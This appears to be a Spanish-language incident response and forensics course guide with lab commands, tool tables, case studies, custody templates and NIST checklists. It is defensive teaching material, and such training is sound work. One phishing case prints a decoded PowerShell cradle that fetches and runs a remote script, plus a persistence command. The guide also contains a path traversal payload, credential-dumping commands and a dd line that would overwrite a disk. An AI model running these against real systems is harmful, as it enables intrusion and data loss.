1. **Primera Llamada (Empatía y Triage):** Recoger nombre, cargo, teléfono, correo, otro contacto, contexto, hora exacta, número de equipos, IP pública, dominio, cifrado existente y protocolos internos (`CIRP`, `BCP`, `DRP`, `Playbook`, `Runbook`).
2. **Step 1 (Preparación):** Confirmar si es incidente, formular **hipótesis inicial** (evoluciona con la investigación), definir **criticidad/prioridad**, seleccionar herramientas/fuentes y designar equipos (**Comité de Crisis** —redes, RRHH, IT, negocio, legal—, **War Room**, equipos técnicos y correos de seguimiento).
3. **Step 2.1 (Análisis):** Emitir Resumen Ejecutivo inicial (1 página: 2/3 texto muy alto nivel sin tecnicismos + 1/3 tabla con *Quién, Cuándo, Dónde, Por qué, Cómo, Terceros*). Investigar evidencias buscando **Modus Operandi**, **Vector de entrada** y **Persistencia**.
4. **Step 2.2 (Detección):** Buscar los IoCs extraídos (URLs, IPs, Hashes, Paths, Procesos, Tareas, Puertos) por toda la infraestructura (Red, Endpoints, Identidad). Crear reglas de monitorización retroalimentando soluciones (**inicialmente sin bloquear, solo detectar**). Si aparecen nuevos IoCs, volver al Step 1 para nueva adquisición.
5. **Step 3.1 (Contención):** *¡Regla clave: no causar un daño superior al propio incidente!*
   - Desconectar totalmente de la red o poner en **solo lectura los backups** (pausar copias y rotación de proxies, LUNs, cabinas).
   - Bloquear/restringir privilegios de cuentas comprometidas **sin borrar usuarios** (preservar evidencia).
   - Bloquear IoCs conocidos, segmentar redes, crear un entorno limpio (**PWN0 / red neta**).
   - Cambio masivo de contraseñas y **reseteo doble del ticket Kerberos (`krbtgt`) en el DC** antes de reconectar.
6. **Step 3.2 (Mitigación / Erradicación):** Se ejecuta cuando ya no hay nuevos descubrimientos. Si hay desconocimiento total del alcance: **"Fuego purificador" / política de tierra quemada** (reconstrucción desde cero). Parchear vulnerabilidades explotadas (sin parchear, volverán a cifrar).
7. **Step 3.3 (Recovery):** Finaliza cuando todos los servicios han sido restaurados y monitorizados. Precaución: backups recientes pueden contener aún la amenaza latente. Recomendar **contraseña en BIOS**.
8. **Step 4 (Post-Incidente):** Evaluación del equipo IR, lecciones aprendidas, actualización de `BCP/DRP`, mejora de reglas de detección y *hardening*.

### 2. Comandos Prácticos de Laboratorio (Linux, Windows, Volatility 3, YARA, Regex)

#### A. Adquisición y Hashing en Linux (Kali / Forense)
```bash
# Cambio de teclado a español e identificación del sistema
setxkbmap es
uname -a

# Listar discos y particiones
sudo fdisk -l
sudo parted -l

# Calcular hash SHA-256 de un archivo o imagen
sha256sum evidencia.img

# Adquisición bit a bit con dd
sudo dd if=/dev/sdb of=/dev/sda status=progress

# Adquisición comprimida con hash integrado (EWF Tools)
sudo ewfacquire -u -C "CASE_ID" -t "disk" -c best /dev/sda

# Recolección de artefactos Unix-like con UAC (Unix-like Artifacts Collector)
sudo su
mkdir evidencia
./uac -p ./profiles/ir_triage.yaml evidencia
```

#### B. Adquisición, Discos y Hashing en Windows / PowerShell
```powershell
# Ver tamaño y modelo de discos físicos
wmic diskdrive get size
wmic diskdrive get model, size

# Calcular Hash SHA-256 (PowerShell moderno)
Get-FileHash -Path "C:\ruta\al\archivo.txt" -Algorithm SHA256

# Calcular Hash SHA-256 usando .NET (útil en entornos restringidos)
$h=[System.Security.Cryptography.SHA256]::Create();[BitConverter]::ToString($h.ComputeHash([IO.File]::OpenRead("C:\ruta\al\fitxer.txt"))).Replace("-","")

# Triage rápido con KAPE (incluyendo Volume Shadow Copies --vss)
.\kape.exe --tsource C: --tdest C:\Users\joselito\Desktop\test --tflush --target !SANS_Triage --vss --zip test --gui
```

#### C. Análisis de Memoria RAM con Volatility 3
*Instalación en entorno virtual Python:*
```powershell
python.exe -m venv venv
.\venv\Scripts\Activate.ps1   # En Linux: source venv/bin/activate
pip install -e ".[full]"
```
*Plugins esenciales para análisis de memoria (`.vmem` / `.raw`):*
```bash
# Línea de comandos de procesos activos
vol.py -f memoria.vmem windows.cmdline.CmdLine

# Escaneo profundo de procesos (incluye ocultos o terminados)
vol.py -f memoria.vmem windows.psscan

# Conexiones y puertos de red
vol.py -f memoria.vmem windows.netscan
vol.py -f memoria.vmem windows.netstat

# Detección de inyecciones de código en memoria y volcado de VADs
vol.py -f memoria.vmem windows.malfind
vol.py -f memoria.vmem windows.vadinfo

# Extracción de hashes y credenciales cacheadas
vol.py -f memoria.vmem windows.hashdump
vol.py -f memoria.vmem windows.cachedump

# Generación de línea de tiempo forense de memoria
vol.py -f memoria.vmem timeliner.Timeliner
```
*(También permite analizar hooks, listado de drivers, servicios, callbacks, ficheros mapeados, handlers, `regexscan` y `strings`).*

#### D. Reglas YARA (Búsqueda de Patrones en Memoria o Disco)
```yara
rule nombredelaregla
{
    strings:
        $var1 = "danielcarreras" nocase
    condition:
        $var1
}
```
*Uso:* Ideal cuando hay una intrusión latente en memoria o pivoteo entre máquinas y necesitamos buscar de forma masiva (ej. con Velociraptor o YARA) qué equipos de 1.000 máquinas contienen una IP, dominio o cadena maliciosa.

#### E. Regex para Análisis Rápido de Logs Web (Access Logs)
- Filtrar peticiones con código HTTP `200 OK`: `"\s+200\s+`
- Filtrar peticiones con códigos HTTP `20x`: `"\s+20[0-9]\s+`
- Revisar `User-Agent` (identifica el cliente/herramienta que hace la petición) y patrones de *Path Traversal* codificados (ej. `/cgi-bin/.%2e/.%2e/.../bin/sh` decodificable con **CyberChef**).

#### F. Filtro de Eventos Críticos para Microsoft Message Analyzer / Visor de Eventos
```text
(((EventLog.EventID == 1102 or EventLog.EventID == 4634 or EventLog.EventID == 4672 or
EventLog.EventID == 4624 or EventLog.EventID == 4673 or EventLog.EventID == 4779 or
EventLog.EventID == 4778) and EventLog.Channel == "Security") or
((EventLog.EventID == 104) and EventLog.Channel == "System") or
((EventLog.EventID == 5) and EventLog.Channel == "Microsoft-Windows-User Profile Service/Operational") or
((EventLog.EventID == 21 or EventLog.EventID == 22 or EventLog.EventID == 23 or EventLog.EventID == 24) and EventLog.Channel == "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational") or
((EventLog.EventID == 1024 or EventLog.EventID == 1029 or EventLog.EventID == 1026 or EventLog.EventID == 1027 or EventLog.EventID == 1102) and EventLog.Channel == "Microsoft-Windows-TerminalServices-RDPClient/Operational") or
((EventLog.EventID == 51) and EventLog.Channel == "Symantec Endpoint Protection Client") or
((EventLog.EventID == 1116) and EventLog.Channel == "Microsoft-Windows-Windows Defender/Operational") or
((EventLog.EventID == 1149) and EventLog.Channel == "Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational"))
```

---

## Parte VI: Mapa Completo de Herramientas y Recursos (con URLs)

### 1. Visibilidad, SIEM, EDR/XDR/NDR y Gestión de Casos
| Categoría | Herramienta | Función Principal | URL de Referencia |
| :--- | :--- | :--- | :--- |
| **SIEM** | **Splunk / QRadar / OSSIM / Sentinel** | Correlación de logs, KQL, alertas | [dev.splunk.com](https://dev.splunk.com/) |
| **EDR/XDR** | **SentinelOne / CrowdStrike / Sophos / Defender / Wazuh** | Detección y contención en endpoints | [edr-telemetry](https://www.edr-telemetry.com/) |
| **NDR** | **Darktrace / Netskope** | Análisis de tráfico con IA | — |
| **Gestión IR** | **DFIR-IRIS** | Plataforma colaborativa Open Source IR | [dfir-iris.org](https://www.dfir-iris.org/) |
| **Gestión IR** | **LUCIA (CCN-CERT) / RT-IR / OTRS** | Ticketing federado ENS / CSIRT | [ccn-cert.cni.es](https://www.ccn-cert.cni.es/) |
| **Documentación** | **Scribe / XMind** | Documentación paso a paso / Mapas mentales | [app.xmind.com](https://app.xmind.com/) |

### 2. Forense Digital, Adquisición y Análisis
| Categoría | Herramienta | Función Principal | URL de Referencia |
| :--- | :--- | :--- | :--- |
| **Triage Win** | **KAPE** | Extracción rápida de artefactos (`!SANS_Triage`) | [kroll.com (KAPE)](https://www.kroll.com/en/services/cyber/incident-response-recovery/kroll-artifact-parser-and-extractor-kape) |
| **Triage Win** | **Cyber Triage / CyLR / Eric Zimmerman Tools** | Análisis automatizado, Timeline Explorer | [ericzimmerman.github.io](https://ericzimmerman.github.io/#!index.md) |
| **Triage Linux** | **UAC (Unix-like Artifacts Collector)** | Recolección forense en Unix/Linux | [github.com/tclahr/uac](https://github.com/tclahr/uac) |
| **Escala / Live** | **Velociraptor / F-Response** | Visibilidad, caza y colección remota | [f-response.com](https://www.f-response.com/) |
| **Imágenes** | **FTK Imager / Arsenal Image Mounter** | Clonado bit a bit y montaje de discos | [exterro.com/ftk-imager](https://www.exterro.com/digital-forensics-software/ftk-imager) |
| **Memoria RAM** | **WinPmem / Volatility 3** | Volcado y análisis forense de RAM | [WinPmem](https://github.com/Velocidex/WinPmem) \| [Volatility3](https://github.com/volatilityfoundation/volatility3) |
| **Procesos / Disco**| **Process Hacker / Sysinternals / WizTree / HxD** | Procesos en memoria, MFT, visor hex | [WizTree](https://diskanalyzer.com/) \| [hexed.it](https://hexed.it/) |
| **Logs / Red** | **SOF-ELK / Message Analyzer / Wireshark / LogonTracer** | Forense de red, PCAP, eventos `.evtx` | [sans.org/tools/sof-elk](https://www.sans.org/tools/sof-elk) |
| **Utilidad** | **CyberChef / Defang.me** | Decodificación (Base64, URL) y ofuscación IOC | [defang.me](https://defang.me/) |
| **Certificación** | **eGarante** | Testigo online para certificar webs/mails | [egarante.com](https://www.egarante.com/) |

### 3. Malware, Sandboxing, Vulnerabilidades y Threat Intelligence (OSINT)
| Categoría | Herramienta | Función Principal | URL de Referencia |
| :--- | :--- | :--- | :--- |
| **Sandboxes** | **ANY.RUN / Joe Sandbox / CAPEv2 / Intezer / UnpacMe** | Ejecución aislada y desempacado | [any.run](https://any.run/) \| [unpac.me](https://www.unpac.me/) |
| **Repositorios** | **VirusTotal / MalwareBazaar / VX-Underground / Malpedia**| Muestras, hashes e informes | [vx-underground.org](https://www.vx-underground.org/) |
| **Ransomware** | **Ransomlook / Ransomwatch / The DFIR Report** | Monitorización de grupos y TTPs | [thedfirreport.com](https://thedfirreport.com/) |
| **Threat Intel** | **MISP / AlienVault OTX / Maltiverse / Cisco Talos** | Compartición de IOCs y análisis | [misp-project.org](https://www.misp-project.org/) \| [talosintelligence.com](https://www.talosintelligence.com/) |
| **IPs / Escáneres**| **AbuseIPDB / Shodan / Censys / Zenmap (Nmap)** | Reputación de IPs y puertos expuestos | [abuseipdb.com](https://www.abuseipdb.com/) \| [shodan.io](https://www.shodan.io/) \| [search.censys.io](https://search.censys.io/) |
| **Phishing / URLs**| **PhishTank / OpenPhish / URLhaus / urlscan.io / Spamhaus / GoPhish** | Verificación de URLs y simulación | [urlscan.io](https://urlscan.io/) \| [urlhaus.abuse.ch](https://urlhaus.abuse.ch/) \| [phishtank.org](https://phishtank.org/) |
| **Certificados** | **crt.sh / Let's Encrypt** | Auditoría y emisión de certificados TLS | [letsencrypt.org](https://letsencrypt.org/) |
| **CVEs / Abuse** | **CVE / CVSS / AWS Abuse / Microsoft MSRC** | Vulnerabilidades y reporte de abuso | [cve.org](https://www.cve.org/) \| [msrc.microsoft.com/report](https://msrc.microsoft.com/report/) |
| **Documentación** | **SANS Posters / Ultimate Windows Security** | Cheatsheets DFIR y Event IDs Windows | [sans.org/posters](https://www.sans.org/posters) \| [ultimatewindowssecurity](https://www.ultimatewindowssecurity.com/securitylog/encyclopedia/default.aspx) |

---

## Parte VII: Casos Prácticos y Ejercicios de Clase

### Caso 1: "TechCat Solutions" — Webshell en Servidor Web IIS
- **Escenario:** Alerta SOC por tráfico saliente sospechoso en servidor Windows + IIS hacia IP externa desconocida por puerto `4444/TCP`. Usuarios reportan lentitud. Antivirus detecta archivos `.aspx` maliciosos en la carpeta web.
- **Análisis:** Recolección de logs de IIS, firewall (IPs/puertos), tráfico de red y antivirus. Hipótesis: explotación de vulnerabilidad *File Upload* (descartando inicialmente *insider* o error de permisos tras confirmar el vector). Severidad: **Alta**.
- **Contención y Erradicación:** Cerrar puerto `4444/TCP` o aislar el segmento, eliminar webshells `.aspx`, reiniciar memoria, revisar permisos y restaurar desde backup limpio tras parchear la vulnerabilidad.
- **Post-Incidente:** Auditoría de código/roles, formación a desarrolladores y actualización continua (CVEs / CVSS / Burp / Nessus).

### Caso 2: Spear Phishing a `jlopez` (14–15 Oct 2025)
- **Escenario:** El usuario `jlopez` reporta a las 19:50 que su PC va lento y apareció un *popup* breve. El EDR lo marca como *Suspicious* (no bloqueado).
- **Análisis:** Origen del archivo en `C:\Users\JLOPEZ\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\...`. Se trata de `factura_pendiente.pdf.lnk` enviado desde `facturacion@pagos.com` (14/10 9:12 GMT+1) solo a él (**Spear Phishing**).
- **Decodificación (CyberChef):** El `.lnk` ejecutaba `powershell -enc ...` en Base64 (`UTF-16LE`). Al decodificarlo revela: `powershell -NoP -NonI -W Hidden -C "IEX (New-Object Net.WebClient).DownloadString('http://empresapagos.com/factura.ps1')"` y persistencia vía `schtasks /create WindowsPUpdate C:\Users\jlopez\Temp\svchost.exe`.
- **Respuesta:** Triage con KAPE (`!SANS_Triage`), análisis de cabeceras del `.eml`, bloqueo de IP/dominio en firewall y filtro de correo, búsqueda ciega en buzones y eliminación de tarea programada.

### Caso 3 (Caso Estrella): Intrusión Compleja, Exfiltración y Golden Ticket (`INC00005050` — 22–23 Oct 2025)
- **Detección (17:15–17:45):** El SOC escala alerta de EDR por tráfico DNS masivo y consultas extremadamente largas (`churro.churro.dominio.com`) desde `WS00004040` (`jlopez`, desarrollador).
- **Análisis y Escalada del Alcance:**
  - Se descubre login previo (17:00) en la **VPN corporativa desde un nodo de salida TOR** con las credenciales de `jlopez`, mientras el usuario no usaba TOR. Causa raíz descubierta al día siguiente vía KAPE: una **extensión maliciosa (*stealer*) instalada en el navegador** del desarrollador desde el día 16.
  - Movimiento lateral rápido (red plana sin VLANs ni reglas de firewall) hacia la **DMZ de BBDD** y **Call Center** (equipos antiguos sin EDR) — alcanzando **~40 máquinas afectadas** y **450 GB exfiltrados**.
  - El volcado de memoria revela ejecución *fileless* de PowerShell (`IEX DownloadString`) descargando **Chisel** (herramienta de *tunneling* HTTP cifrado usada como backdoor y canal de extracción).
  - Se detecta RDP hacia el **Controlador de Dominio (DC)**, instalación de **AnyDesk** en `C:\Windows\Users\Public\`, el binario **`legal.exe` (confirmado como Ransomware)** y actividad de una cuenta anómala (`fideos.locos` / usuario fantasma / **Golden Ticket** tras comprometer `krbtgt` y realizar dump LDAP contra cabinas de backup/storage).
- **Contención y Erradicación:**
  - Bloqueo de `domini1.com` y `domini2.com` (fallback del atacante), expulsión de sesiones VPN y bloqueo de nodos TOR, corte de salida a internet de la DMZ de BBDD (19:03).
  - Eliminación de persistencia (servicios generados al reiniciar/hibernar, AnyDesk, ransomware antes de que cifrara), **reseteo doble de la cuenta `krbtgt`** para invalidar el Golden Ticket y rotación masiva de credenciales.
- **Lecciones Aprendidas:** Implantar **MFA obligatorio en VPN**, desplegar EDR en el 100% del parque (incluido Call Center), segmentación estricta de redes (DMZ/Ofimática/Call Center), bloqueo de TOR y control/auditoría de salidas DNS y PowerShell.

### Caso 4: Alerta DLP — Posible Exfiltración Interna (`mmartinez` — 27 Oct 2025)
- **Escenario:** A las 19:37 salta regla por defecto del DLP: *"Acceso anómalo de `mmartinez`"* al File Server `\\dominio\FS-00-VENTAS` fuera de horario laboral.
- **Análisis:** KAPE rápido (19:40–19:47) muestra carpeta `C:\Users\mmartinez\Work_temp` en `$MFT` con copia de `\ventas\**\*`, moviéndose después hacia `fs01_usuarios` y una nube externa anonimizada. No hay PowerShell.
- **Gestión Crítica:** La VM era compartida por dos empleados conflictivos de Gestión (identificados por RRHH). Se convoca **Comité de Crisis (Redes, RRHH, IT, Negocio, Legal)** antes de actuar, se realiza **cadena de custodia de logs/equipos ante notario** para validez judicial laboral y se mantiene hipótesis principal de acción interna intencionada (y robo de credenciales como hipótesis secundaria).

### Caso 5: Falso Positivo por Firma JA3 coincidente con Cobalt Strike (3 Nov 2025)
- **Escenario:** Alerta alta del IDS por firma TLS **JA3** coincidente con Cobalt Strike en equipo con permisos sobre dispositivos **OT**. El usuario instaló una extensión de navegador desde GitHub.
- **Lección Clave:** Se explica a dirección la diferencia entre **indicio** y **evidencia**. El análisis forense de la extensión y del PCAP demuestra que el *beacon* cada 2 minutos era **telemetría legítima** programada de forma idéntica a otras librerías comerciales. Pasa a *Falso Positivo* y en Post-Incidente se mejora la regla de correlación del SOC antes de escalar a L3.

### Otros Ejercicios Breves de Clase
- **Servidor perdido en OVH (`5.135.149.51`):** Identificación de proveedor mediante Whois/IPinfo (`OVH SAS`), revisión de puertos publicados con `Shodan`/`ZoomEye`/`Zenmap` y procesos en ejecución.
- **Falso Positivo en Logs Web (9 Oct 2025):** Escaneo automatizado buscando `.git/HEAD`, `.aws/credentials` e intento de *Path Traversal* (`/cgi-bin/%%32%65...` -> `.%2e/.../bin/sh`). Al verificar con Regex (`"\s+200\s+`), todas las respuestas eran `404`; el ataque no fue explotado.

---

## Parte VIII: Plantillas Oficiales (Evidencias, Custodia e Informes)

### 1. Plantilla de Registro de Adquisición y Cadena de Custodia (ISO 27037)

```markdown
# FORMULARIO ININTERRUMPIDO DE CADENA DE CUSTODIA Y ADQUISICIÓN

## A. Portada del Caso
- **Case ID:** [Ej. CASO_ACME-20251013]
- **Nombre del incidente / investigación:**
- **Responsable del caso:**
- **Fecha/hora de apertura (con Zona Horaria):** [Ej. 2025-10-13 20:49 UTC+02]

## B. Registro de Evidencia (Una sección por elemento)
- **Evidence ID:** [Ej. EVIDENCIA-20251013-01]
- **Tipología:** [ ] Física  [ ] Lógica  [ ] Mixta
- **Descripción detallada:** [Ej. Disco duro / Archivo dump RAM / Log servidor]
- **Marca / Modelo / S/N / MAC / IP:**
- **Condición / Estado:** [ ] Encendido  [ ] Apagado  [ ] Sellado/Precintado  [ ] Cifrado (BitLocker/VeraCrypt: S/N)
- **Ubicación del hallazgo (Dirección, Ciudad, CP, País, Sala):**
- **Encontrado por (Nombre, Rol, Organización, Contacto):**
- **Fecha/hora del hallazgo (con TZ):**
- **Fotos de referencia (IDs/Nombres):**

## C. Preservación y Adquisición Técnica
- **Método de preservación:** [ ] Imagen forense (bit a bit)  [ ] Copia lógica  [ ] Volcado RAM  [ ] Solo custodia
- **Herramienta(s) y versión / Writeblocker utilizado:** [Ej. FTK Imager 4.7 / Tableau T35u / WinPmem]
- **Parámetros / Comando exacto utilizado:**
- **Inicio adquisición (TZ):** ____________ | **Fin adquisición (TZ):** ____________
- **Hash SHA-256 (Origen):** `________________________________________________________________`
- **Hash SHA-256 (Destino / Copia de trabajo):** `________________________________________________________________`
  *(Nota: No usar MD5 ni SHA-1 por riesgo de colisiones).*

## D. Registro de Transferencias (Custodia)
| # | Fecha y Hora (TZ) | Motivo / Acción | Entrega (Nombre, DNI/Cargo, Firma) | Recibe (Nombre, DNI/Cargo, Firma) |
|---|---|---|---|---|
| 1 | | Adquisición inicial | | |
| 2 | | Traslado a laboratorio | | |
```

### 2. Plantilla de Informe Ejecutivo para Gerencia (Máx. 1 Carilla — Sin Tecnicismos)

**Reglas de Oro de Clase:** Máximo 1 página, **0 terminología técnica** (en lugar de EDR/SIEM decir *"herramientas de seguridad"*), evitar primera persona, usar **negritas** estratégicas, explicar *cómo se inicia (Paciente 0)*, *la principal hipótesis* y responder en el texto a: **¿Qué ha sucedido? ¿Cuándo (día y hora)? ¿Cómo? ¿Por qué? ¿Quién ha estado involucrado?**

> **Asunto: Informe Ejecutivo — Estado del Incidente de Seguridad**
>
> El pasado **[día y mes]** a las **[hora]**, las herramientas de seguridad detectaron una actividad irregular en **[área/sistema afectado en términos de negocio]**. El incidente fue originado por **[actor / amenaza: ej. un grupo externo con motivaciones financieras o un acceso indebido mediante credenciales sustraídas de un empleado]**, quien logró acceder a **[información o sistemas clave de la compañía]**.
>
> El impacto potencial de este suceso supone **[ej. la exposición confidencial de X volumen de información / el riesgo de interrupción operativa del servicio]**. Se ha definido como **hipótesis principal** que **[explicación sencilla de la causa más probable]**, manteniendo como hipótesis secundaria **[alternativa plausible]**.
>
> Desde el momento de la detección se activó el comité de crisis y se aplicaron medidas inmediatas de **contención** para frenar la actividad y proteger la información crítica. Actualmente el equipo se encuentra ejecutando la fase de **erradicación y limpieza**, tras la cual se restaurarán los servicios de forma segura y se implantarán medidas preventivas de refuerzo (como la verificación adicional en los accesos) para evitar que vuelva a ocurrir.

### 3. Estructura de Informe Técnico / de Cierre (CCN-STIC-817 Anexo B & Forense)
1. **Resumen del Análisis y Alcance.**
2. **Limitaciones de la Investigación:** Explicar explícitamente qué preguntas no se pueden responder y *por qué* (ej. rotación de logs, pérdida de RAM al reiniciar, falta de SIEM/EDR en un segmento).
3. **Orígenes de lo Recolectado:** Listado de fuentes, ficheros analizados, herramientas/versiones utilizadas y **hashes SHA-256** de los artefactos clave.
4. **Línea Temporal (Timeline) y Detalle Técnico:** Descripción cronológica con fechas en formato unificado (UTC/TZ), IoCs y tácticas (MITRE/Kill Chain).
5. **Nivel de Peligrosidad Final e Impacto (CCN-STIC-817):** Tipología de datos/sistemas, grado de afectación, interrupción del servicio, tiempos y costes propios/ajenos, pérdidas económicas, extensión geográfica y daño reputacional.
6. **Acciones de Contención, Erradicación, Recuperación y Recomendaciones.**

---

## Parte IX: Checklists Operativos (Accesos Directos para GitHub)

Para utilizarlos en GitHub como accesos directos dentro de este documento principal o enlazarlos a archivos independientes dentro de una carpeta `/checklists/` en tu repositorio:

### 🔗 Índice de Accesos Directos

| Checklist | Uso Principal | Acceso Directo en este MD | Ruta sugerida si se divide en GitHub |
| :--- | :--- | :--- | :--- |
| **1. Checklist de Primera Hora (Área Zero)** | Phishing / Malware / Primera llamada | [Ir a Checklist 1](#checklist-1-primera-llamada-y-primera-hora-área-zero) | [`./checklists/01-primera-hora.md`](./checklists/01-primera-hora.md) |
| **2. Table 3-5: Incident Handling Checklist** | Ciclo completo NIST SP 800-61r2 | [Ir a Checklist 2](#checklist-2-nist-sp-800-61r2--table-3-5-incident-handling-checklist) | [`./checklists/02-nist-800-61-table-3-5.md`](./checklists/02-nist-800-61-table-3-5.md) |
| **3. Appendix G: Crisis Handling Steps** | Actuación rápida sin capacidad IR previa | [Ir a Checklist 3](#checklist-3-nist-sp-800-61r2--appendix-g-crisis-handling-steps) | [`./checklists/03-nist-appendix-g-crisis.md`](./checklists/03-nist-appendix-g-crisis.md) |
| **4. Kill Chain Analysis & QA** | Mapeo de artefactos de intrusión | [Ir a Checklist 4](#checklist-4-kill-chain-analysis--qa-plantilla-de-análisis) | [`./checklists/04-kill-chain-analysis.md`](./checklists/04-kill-chain-analysis.md) |

---

### Checklist 1: Primera Llamada y Primera Hora ("Área Zero")

- [ ] **1. Recolección empática inicial:** Nombre, cargo, teléfono, correo de contacto, contexto y protocolos internos (`CIRP`, `BCP`, `DRP`, `Playbook`).
- [ ] **2. Identificar activo y usuario:** Nombre del equipo (`Hostname`), IP, dominio al que pertenece, rol del usuario y si es administrador.
- [ ] **3. Evidencia inicial:** Recuperar email `.eml`/`.msg` con cabeceras completas o ruta/alerta del EDR; entrevistar al usuario (¿clic?, ¿descarga?, ¿credenciales?).
- [ ] **4. Abrir bitácora y ticket:** Registrar hora exacta (con TZ), síntomas y alcance preliminar.
- [ ] **5. Contención en el equipo:** Aislar de la red (desconectar cable/Wi-Fi o aislamiento por EDR). **NO apagar ni reiniciar** (preservar RAM).
- [ ] **6. Contención de identidad:** Deshabilitar o resetear contraseña y cerrar todas las sesiones activas (VPN, M365, etc.) **sin borrar el usuario**.
- [ ] **7. Bloqueo perimetral y limpieza:** Bloquear dominios/IPs/hashes en firewall/proxy/filtro de correo y purgar correos idénticos en otros buzones.
- [ ] **8. Escalar:** Notificar al responsable de seguridad / CSIRT / Comité de Crisis si supera umbrales.

---

### Checklist 2: NIST SP 800-61r2 — Table 3-5. Incident Handling Checklist

#### Detection and Analysis
- [ ] **1.** Determine whether an incident has occurred
  - [ ] **1.1** Analyze the precursors and indicators
  - [ ] **1.2** Look for correlating information
  - [ ] **1.3** Perform research (e.g., search engines, knowledge base)
  - [ ] **1.4** As soon as the handler believes an incident has occurred, begin documenting the investigation and gathering evidence
- [ ] **2.** Prioritize handling the incident based on the relevant factors (functional impact, information impact, recoverability effort, etc.)
- [ ] **3.** Report the incident to the appropriate internal personnel and external organizations

#### Containment, Eradication, and Recovery
- [ ] **4.** Acquire, preserve, secure, and document evidence
- [ ] **5.** Contain the incident
- [ ] **6.** Eradicate the incident
  - [ ] **6.1** Identify and mitigate all vulnerabilities that were exploited
  - [ ] **6.2** Remove malware, inappropriate materials, and other components
  - [ ] **6.3** If more affected hosts are discovered (e.g., new malware infections), repeat the Detection and Analysis steps (1.1, 1.2) to identify all other affected hosts, then contain (5) and eradicate (6) the incident for them
- [ ] **7.** Recover from the incident
  - [ ] **7.1** Return affected systems to an operationally ready state
  - [ ] **7.2** Confirm that the affected systems are functioning normally
  - [ ] **7.3** If necessary, implement additional monitoring to look for future related activity

#### Post-Incident Activity
- [ ] **8.** Create a follow-up report
- [ ] **9.** Hold a lessons learned meeting (mandatory for major incidents, optional otherwise)

---

### Checklist 3: NIST SP 800-61r2 — Appendix G. Crisis Handling Steps

*(Pasos de referencia rápida ante un incidente grave cuando la organización no dispone de capacidad formal de IR)*

- [ ] **1. Document everything:** Registrar cada acción realizada, cada evidencia y cada conversación con usuarios, propietarios de sistemas y otros implicados.
- [ ] **2. Find a coworker who can provide assistance:** Trabajar al menos entre dos personas (mientras una ejecuta acciones técnicas, la otra documenta).
- [ ] **3. Analyze the evidence to confirm that an incident has occurred:** Investigar mediante buscadores, documentación de software y otros técnicos internos.
- [ ] **4. Notify the appropriate people within the organization:** Informar al CIO, CISO y responsable local de seguridad usando canales seguros (si el correo está comprometido, **no** usar el correo).
- [ ] **5. Notify US-CERT and/or other external organizations** (en España: **CCN-CERT / INCIBE-CERT**) para solicitar asistencia.
- [ ] **6. Stop the incident if it is still in progress:** Desconectar los sistemas afectados de la red o modificar reglas de firewall/router (ej. ante un DoS).
- [ ] **7. Preserve evidence from the incident:** Hacer copias de seguridad (preferiblemente imágenes de disco completas, no solo copias de ficheros) y copias de logs relacionados.
- [ ] **8. Wipe out all effects of the incident:** Eliminar infecciones, software no autorizado, troyanos y cambios realizados. Si un sistema fue totalmente comprometido, reconstruir desde cero o restaurar desde un backup limpio verificado.
- [ ] **9. Identify and mitigate all vulnerabilities that were exploited:** Corregir los fallos en SO o aplicaciones para evitar la recurrencia.
- [ ] **10. Confirm that operations have been restored to normal:** Verificar que datos, aplicaciones y servicios operan correctamente.
- [ ] **11. Create a final report:** Detallar el proceso de gestión e incluir un resumen ejecutivo con lo sucedido y cómo una capacidad formal de IR ayudaría a limitar el daño más rápido.

---

### Checklist 4: Kill Chain Analysis & QA (Plantilla de Análisis)

#### 1. Reconnaissance (Targeted System — Patient Zero)
- **Computer Name:** `____________________` | **Logged-in Username:** `____________________`
- **Operating System:** `____________________` | **MAC Address:** `____________________`
- **Vulnerable Applications:** `____________________` | **Host IP Address(es):** `____________________`

#### 2. Delivery (Attacker Infrastructure and Dropper File)
- **Malicious Domains:** `____________________` | **IP Addresses:** `____________________`
- **Dropper File Name:** `____________________` | **Dropper File Type:** `____________________`

#### 3. Exploitation (Infection Vector)
- [ ] Email: Attachment | [ ] Web: Phishing Link | [ ] Active Exploitation
- [ ] Email: Phishing Link | [ ] Web: Exploit Kit | [ ] Other: `____________________`

#### 4. Installation (Malware Binary)
- **File Name:** `____________________` | **File Type:** `____________________`
- **Malware Family Name:** `____________________`

#### 5. Command and Control (C2 Communications)
- **Domains Contacted:** `____________________` | **IPs Contacted:** `____________________`
- **URLs Contacted:** `____________________`

#### 6. Actions on Objective (Threat Behavior)
- [ ] Process injection detected? (if so, which process): `____________________`
- [ ] Escalation of privileges detected? (if so, which method): `____________________`
- [ ] PowerShell / scripting commands detected? (if so, list): `____________________`
- **Known Malware Capabilities:** `________________________________________________`

#### 7. Executive Summary (Timeline & Recommendations)
- **Date/Time of Patient Zero initial infection:** `____________________`
- **Total number of systems affected:** `____________________`
- **Timeline:** `[T0] -------- [T1] -------- [T2] -------- [T3] -------- [T4] -------->`
- **Security recommendations:** `________________________________________________`
